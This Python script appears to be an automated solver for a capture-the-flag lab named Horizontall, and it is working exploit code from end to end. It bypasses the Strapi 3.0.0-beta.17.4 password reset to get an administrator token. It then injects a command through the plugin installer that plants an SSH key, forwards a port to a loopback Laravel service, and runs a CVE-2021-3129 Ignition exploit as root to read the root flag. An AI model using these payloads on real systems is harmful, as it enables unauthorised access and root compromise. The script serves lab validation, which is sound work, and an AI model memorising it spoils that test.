#!/usr/bin/env python3
"""Fresh-target player path: public IP:80 -> Strapi reset/RCE -> SSH User -> Laravel Root."""
from __future__ import annotations

import base64
import os
from pathlib import Path
import re
import subprocess
import socket
import tempfile
import time

import requests

TARGET = os.environ.get("TARGET_HOST", "fullchain-target")
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
STAGE = os.environ.get("HORIZONTALL_STAGE", "root").lower()
if STAGE not in {"stage-one", "root"}:
    raise SystemExit("HORIZONTALL_STAGE must be stage-one or root")
TARGET_IP = socket.gethostbyname(TARGET)
HTTP = f"http://{TARGET_IP}"


def require(condition: bool, message: str) -> None:
    if not condition:
        raise SystemExit("FAIL: " + message)


def ssh_command(key: Path, command: str, timeout: int = 15) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [
            "ssh",
            "-i", str(key),
            "-p", "22",
            "-o", "BatchMode=yes",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "LogLevel=ERROR",
            "-o", "ConnectTimeout=6",
            f"strapi@{TARGET}",
            command,
        ],
        capture_output=True,
        text=True,
        timeout=timeout,
    )


def main() -> None:
    session = requests.Session()

    # Start from the public default virtual host by IP/target address. Discover
    # the API Host from the same JavaScript asset a learner receives.
    home = session.get(HTTP + "/", timeout=20)
    home.raise_for_status()
    require("Horizontall" in home.text, "public HTTP entry did not serve the Horizontall site")
    bundle = session.get(HTTP + "/assets/app.js", timeout=20)
    bundle.raise_for_status()
    require("api-prod.horizontall.test/reviews" in bundle.text,
            "public JavaScript did not disclose the API virtual host")
    print(f"PASS: direct IP:80 entry {TARGET_IP} and API hostname discovered from the public frontend")

    api_headers = {
        "Host": "api-prod.horizontall.test",
        "Accept": "application/json",
    }
    init = session.get(HTTP + "/admin/init", headers=api_headers, timeout=20)
    init.raise_for_status()
    version = init.json()["data"]["strapiVersion"]
    require(version == "3.0.0-beta.17.4", "unexpected Strapi version: " + str(version))

    # Reproduce the original Strapi reset-token object-filter flaw. The
    # vulnerable Bookshelf adapter drops the plain-object predicate, selecting
    # the administrator record and returning a valid JWT.
    reset = session.post(
        HTTP + "/admin/auth/reset-password",
        headers={**api_headers, "Content-Type": "application/json"},
        json={
            "code": {"$gt": 0},
            "password": "TTP-Horizontall-Reset-2026!",
            "passwordConfirmation": "TTP-Horizontall-Reset-2026!",
        },
        timeout=25,
    )
    require(reset.status_code == 200, "Strapi reset-token bypass failed: HTTP " + str(reset.status_code))
    jwt = reset.json().get("jwt")
    require(isinstance(jwt, str) and len(jwt) > 20, "Strapi did not return an administrator JWT")
    print("PASS: Strapi 3.0.0-beta.17.4 reset-token flaw returned an administrator JWT")

    with tempfile.TemporaryDirectory(prefix="horizontall-player-") as directory:
        key = Path(directory) / "id_ed25519"
        subprocess.run(
            ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key)],
            check=True,
            timeout=15,
        )
        public_key = Path(str(key) + ".pub").read_text(encoding="utf-8").strip()
        require(public_key.startswith("ssh-ed25519 "), "player SSH key generation failed")

        # The vulnerable plugin installer concatenates the supplied plugin
        # value into a shell command. Append only this disposable player's
        # public key to the real strapi account authorized_keys file.
        plugin = "documentation && $(echo '" + public_key + "' >> /opt/strapi/.ssh/authorized_keys)"
        try:
            session.post(
                HTTP + "/admin/plugins/install",
                headers={
                    **api_headers,
                    "Authorization": "Bearer " + jwt,
                    "Content-Type": "application/json",
                },
                json={"plugin": plugin, "port": "1337"},
                timeout=8,
            )
        except requests.RequestException:
            # The real installer can remain busy running npm; the out-of-band
            # SSH check below is the actual proof that the injected command ran.
            pass

        identity = None
        deadline = time.monotonic() + 50
        while time.monotonic() < deadline:
            result = ssh_command(key, "id -u && id -un && cat /home/developer/user.txt")
            if result.returncode == 0:
                identity = result.stdout.strip().splitlines()
                break
            time.sleep(1)
        require(identity == ["1001", "strapi", EXPECTED_USER],
                "plugin-install command injection did not establish SSH strapi and return the exact User Flag")
        print("PASS: authenticated plugin-install command injection -> SSH strapi -> exact User Flag")
        root_access = ssh_command(key, "test -r /root/root.txt")
        require(root_access.returncode != 0, "the strapi account unexpectedly has read access to the Root Flag")
        print("PASS: SSH strapi cannot read the Root Flag")
        if STAGE == "stage-one":
            print("HORIZONTALL_STAGE_ONE_PLAYER=PASS")
            return

        tunnel = subprocess.Popen(
            [
                "ssh",
                "-i", str(key),
                "-p", "22",
                "-o", "BatchMode=yes",
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "LogLevel=ERROR",
                "-o", "ExitOnForwardFailure=yes",
                "-N",
                "-L", "18000:127.0.0.1:8000",
                f"strapi@{TARGET}",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        try:
            ready = False
            deadline = time.monotonic() + 30
            while time.monotonic() < deadline:
                if tunnel.poll() is not None:
                    raise SystemExit("FAIL: SSH local-forward process exited")
                try:
                    response = requests.get("http://127.0.0.1:18000/", timeout=3)
                    if response.status_code == 200:
                        ready = True
                        break
                except requests.RequestException:
                    time.sleep(1)
            require(ready, "SSH forwarding did not reach the loopback-only Laravel service")

            profiles = requests.get("http://127.0.0.1:18000/profiles", timeout=20)
            require(profiles.status_code == 500, "Laravel debug endpoint did not return its expected exception")
            require(
                "/home/developer/myproject/resources/views/profile/index.blade.php" in profiles.text,
                "Laravel debug page did not reveal the application path",
            )
            print("PASS: SSH local forwarding exposed the real loopback Laravel debug application")

            # The pinned public exploit/PHAR-GGC dependencies are built into the
            # separate attacker image. This runs the real Ignition solution
            # deserialization chain and returns command output over HTTP.
            def ignition(command: str) -> str:
                result = subprocess.run(
                    [
                        "python",
                        "/opt/cve/exploit.py",
                        "http://127.0.0.1:18000",
                        "Monolog/RCE1",
                        command,
                    ],
                    cwd="/opt/cve",
                    capture_output=True,
                    text=True,
                    timeout=180,
                )
                output = result.stdout + "\\n" + result.stderr
                require(
                    result.returncode == 0,
                    "CVE-2021-3129 exploit process failed for " + repr(command) + ": " + output[-1800:],
                )
                require(
                    "PHAR deserialized" in output or "Exploited" in output,
                    "Ignition did not confirm PHAR deserialization for " + repr(command) + ": " + output[-1800:],
                )
                return output

            identity_output = ignition("id")
            require("uid=0(root)" in identity_output, "Ignition command execution did not run as root: " + identity_output[-1800:])
            root_output = ignition("printf 'ROOTFLAG_BASE64:'; base64 -w0 /root/root.txt; printf '\\n'")
            encoded_flag = re.search(r"ROOTFLAG_BASE64:([A-Za-z0-9+/=]+)", root_output)
            require(encoded_flag is not None, "Ignition command output did not contain the encoded Root Flag: " + root_output[-1800:])
            decoded_flag = base64.b64decode(encoded_flag.group(1)).decode("utf-8").strip()
            require(decoded_flag == EXPECTED_ROOT, "Ignition command execution did not return the exact Root Flag: " + root_output[-1800:])
            print("PASS: Laravel Ignition 2.5.1 CVE-2021-3129 -> UID 0 -> exact Root Flag")
        finally:
            tunnel.terminate()
            try:
                tunnel.wait(timeout=10)
            except subprocess.TimeoutExpired:
                tunnel.kill()

    print("HORIZONTALL_ROOT_PLAYER=PASS")


if __name__ == "__main__":
    main()
